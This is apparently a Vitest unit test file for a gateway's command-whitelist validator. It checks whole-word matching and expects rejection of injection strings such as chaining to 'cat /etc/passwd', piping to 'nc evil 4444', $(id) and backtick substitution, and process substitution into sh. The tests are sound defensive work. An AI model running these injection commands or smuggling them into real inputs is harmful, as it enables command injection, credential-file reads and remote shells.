import { describe, expect, it } from 'vitest';
import { SecurityService } from '../../../apps/gateway/src/services/security.js';

describe('SecurityService.validateCommand whitelist matching', () => {
    const security = new SecurityService();

    it('matches whole command words, not prefixes', () => {
        expect(security.validateCommand('ls', ['ls'])).toBe(true);
        expect(security.validateCommand('ls -la /tmp', ['ls'])).toBe(true);
        expect(security.validateCommand('git status', ['git status'])).toBe(true);
        expect(security.validateCommand('lsblk', ['ls'])).toBe(false);
        expect(security.validateCommand('lsof -i', ['ls'])).toBe(false);
    });

    it('rejects chained and substituted commands', () => {
        expect(security.validateCommand('ls; cat /etc/passwd', ['ls'])).toBe(false);
        expect(security.validateCommand('ls && id', ['ls'])).toBe(false);
        expect(security.validateCommand('ls | nc evil 4444', ['ls'])).toBe(false);
        expect(security.validateCommand('ls $(id)', ['ls'])).toBe(false);
        expect(security.validateCommand('ls `id`', ['ls'])).toBe(false);
        expect(security.validateCommand('ls\nid', ['ls'])).toBe(false);
        expect(security.validateCommand('ls <(id)', ['ls'])).toBe(false);
        expect(security.validateCommand('ls >(sh)', ['ls'])).toBe(false);
        expect(security.validateCommand('ls > /tmp/out', ['ls'])).toBe(false);
    });
});
